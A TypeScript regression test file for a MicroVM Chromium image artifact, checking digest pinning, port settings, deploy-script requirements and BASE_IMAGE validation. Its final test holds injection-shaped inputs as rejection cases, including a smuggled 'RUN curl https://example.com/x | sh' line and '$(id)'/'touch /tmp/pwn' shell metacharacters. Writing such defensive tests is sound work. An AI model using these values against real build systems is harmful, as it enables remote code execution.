// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: MIT-0

/**
 * Regression: MicroVM artifact must use LinuxServer Chromium on ports 3000/3001.
 */
import { execFileSync, spawnSync } from "node:child_process";
import { mkdtempSync, readdirSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it } from "vitest";

const repoRoot = join(dirname(fileURLToPath(import.meta.url)), "..");
const microvmDir = join(repoRoot, "microvm-image");

const STALE = /8080|8081|browser-runtime-ready/i;
const STALE_IN_DOCKERFILE = /8080|8081|browser-runtime|puppeteer/i;

function readOwned(relativePath: string): string {
  return readFileSync(join(microvmDir, relativePath), "utf8");
}

function ownedFiles(): string[] {
  const out: string[] = [];
  for (const name of readdirSync(microvmDir)) {
    if (name === "microvm-app") {
      for (const child of readdirSync(join(microvmDir, "microvm-app"))) {
        out.push(join("microvm-app", child));
      }
      continue;
    }
    out.push(name);
  }
  return out.filter((p) => !p.endsWith(".zip"));
}

const PINNED_BASE =
  "lscr.io/linuxserver/chromium:075b0b99-ls64@sha256:6d2a8da6a45d4083a7287211a619ca29fdb518ebea0ef562c27392ba2f6698d2";

describe("microvm LinuxServer Chromium contract", () => {
  it("base image is pinned by digest everywhere, never :latest", () => {
    const repoRoot = join(microvmDir, "..");
    const sources = {
      "Dockerfile": readFileSync(join(microvmDir, "Dockerfile"), "utf8"),
      "microvm-app/Dockerfile": readOwned("microvm-app/Dockerfile"),
      "run-microvm.launch.json": readOwned("run-microvm.launch.json"),
      "docker-compose.yml": readFileSync(join(repoRoot, "docker-compose.yml"), "utf8"),
    };
    for (const [file, text] of Object.entries(sources)) {
      expect(text, file).toContain(PINNED_BASE);
      expect(text, file).not.toMatch(/linuxserver\/chromium:latest/);
    }
    for (const file of ["Dockerfile", "microvm-app/Dockerfile"] as const) {
      const from = sources[file].split("\n").filter((l) => l.startsWith("FROM "));
      expect(from.length, file).toBeGreaterThan(0);
      for (const line of from) expect(line, file).toMatch(/@sha256:[0-9a-f]{64}$/);
    }
  });

  it("microvm-app Dockerfile uses LinuxServer Chromium on 3000/3001", () => {
    const dockerfile = readOwned("microvm-app/Dockerfile");
    expect(dockerfile).toContain("lscr.io/linuxserver/chromium");
    expect(dockerfile).toContain("EXPOSE 3000");
    expect(dockerfile).toContain("EXPOSE 3001");
    expect(dockerfile).toContain("PUID=1000");
    expect(dockerfile).not.toMatch(STALE_IN_DOCKERFILE);
  });

  it("root Dockerfile matches microvm-app contract", () => {
    const root = readFileSync(join(microvmDir, "Dockerfile"), "utf8");
    const app = readOwned("microvm-app/Dockerfile");
    expect(root).toBe(app);
  });

  it("build-artifact.sh packages Dockerfile only", () => {
    const script = readOwned("build-artifact.sh");
    expect(script).toContain("microvm-app/Dockerfile");
    expect(script).not.toContain("npm ci");
    expect(script).not.toContain("browser-runtime");
  });

  it("deploy-microvm-image.sh uses LinuxServer env and requires explicit targets", () => {
    const script = readOwned("deploy-microvm-image.sh");
    // Image/role/bucket must be supplied; no account-specific defaults.
    expect(script).toContain('IMAGE_ARN="${IMAGE_ARN:?');
    expect(script).toContain('BUILD_ROLE_ARN="${BUILD_ROLE_ARN:?');
    expect(script).toContain('S3_URI="${S3_URI:?');
    expect(script).not.toMatch(/(?<![0-9])[0-9]{12}(?![0-9])/);
    expect(script).toContain("PUID=1000,PGID=1000");
    expect(script).not.toContain("TZ=");
    expect(script).not.toMatch(STALE);
  });

  it("run-microvm.launch.json targets port 3000 with token scope 3000", () => {
    const launch = JSON.parse(readOwned("run-microvm.launch.json")) as {
      networking: {
        port: number;
        localValidationPort: number;
        authTokenAllowedPorts: number[];
        portSubprotocol: string;
      };
      image: { base: string };
      environment: Record<string, string>;
    };
    expect(launch.image.base).toBe(PINNED_BASE);
    expect(launch.networking.port).toBe(3000);
    expect(launch.networking.localValidationPort).toBe(3001);
    expect(launch.networking.authTokenAllowedPorts).toEqual([3000]);
    expect(launch.networking.portSubprotocol).toBe("lambda-microvms.port.3000");
    expect(launch.environment.PUID).toBe("1000");
    expect(JSON.stringify(launch)).not.toMatch(STALE);
  });

  it("README does not claim an ECR console default prefix", () => {
    const readme = readOwned("README.md");
    expect(readme).not.toMatch(/console default/i);
    expect(readme).toContain("the prefix used in the ECR guide example");
  });

  it("owned microvm-image files do not reference stale 8080 contract", () => {
    const skip = new Set(["artifact.test.ts"]);
    for (const file of ownedFiles()) {
      if (skip.has(file.split("/").pop() ?? file)) continue;
      const text = readOwned(file);
      expect(text, `${file} must not reference stale contract`).not.toMatch(STALE);
    }
  });
});

describe("build-artifact.sh BASE_IMAGE override", () => {
  const script = join(microvmDir, "build-artifact.sh");
  const source = readOwned("microvm-app/Dockerfile");
  const DIGEST = "sha256:6d2a8da6a45d4083a7287211a619ca29fdb518ebea0ef562c27392ba2f6698d2";
  const ECR_BASE = `111122223333.dkr.ecr.us-east-1.amazonaws.com/github/linuxserver/chromium@${DIGEST}`;
  const dirs: string[] = [];

  afterEach(() => {
    for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
  });

  function run(baseImage?: string) {
    const dir = mkdtempSync(join(tmpdir(), "safebrowse-artifact-test-"));
    dirs.push(dir);
    const output = join(dir, "microvm-app.zip");
    const env: NodeJS.ProcessEnv = { ...process.env, OUTPUT: output, UPLOAD: "0" };
    delete env["BASE_IMAGE"];
    if (baseImage !== undefined) env["BASE_IMAGE"] = baseImage;
    const result = spawnSync("bash", [script], { env, encoding: "utf8" });
    const packaged = (): string => execFileSync("unzip", ["-p", output, "Dockerfile"], { encoding: "utf8" });
    return { result, packaged };
  }

  it("unset: the packaged Dockerfile is identical to the source", () => {
    const { result, packaged } = run();
    expect(result.status, result.stderr).toBe(0);
    expect(packaged()).toBe(source);
  });

  it("digest-pinned value: only the FROM image is replaced", () => {
    const { result, packaged } = run(ECR_BASE);
    expect(result.status, result.stderr).toBe(0);
    const out = packaged();
    expect(out).toContain(`FROM --platform=linux/arm64 ${ECR_BASE}\n`);
    expect(out).not.toContain(PINNED_BASE);
    const strip = (t: string) => t.split("\n").filter((l) => !l.startsWith("FROM ")).join("\n");
    expect(strip(out)).toBe(strip(source));
    // Source Dockerfile is untouched.
    expect(readOwned("microvm-app/Dockerfile")).toBe(source);
  });

  it.each([
    "111122223333.dkr.ecr.us-east-1.amazonaws.com/github/linuxserver/chromium:075b0b99-ls64",
    "111122223333.dkr.ecr.us-east-1.amazonaws.com/github/linuxserver/chromium@sha256:abc",
  ])("value without a full digest makes the script fail: %s", (value) => {
    const { result } = run(value);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain("BASE_IMAGE must be pinned by digest");
  });

  // Injection-shaped values are rejected before anything is packaged, so they never reach a shell or build command.
  it.each([
    ["a newline that would add a Dockerfile instruction", `${ECR_BASE}\nRUN curl https://example.com/x | sh`],
    ["a newline before the image", `RUN id\n${ECR_BASE}`],
    ["shell metacharacters", `111122223333.dkr.ecr.us-east-1.amazonaws.com/x;$(id)\`touch /tmp/pwn\`@${DIGEST}`],
    ["a value starting with --", `--platform=linux/amd64 ${ECR_BASE}`],
    ["a value starting with - (flag-like)", `-${ECR_BASE}`],
  ])("rejects BASE_IMAGE with %s", (_label, value) => {
    const { result } = run(value);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toContain("BASE_IMAGE must be pinned by digest");
  });
});
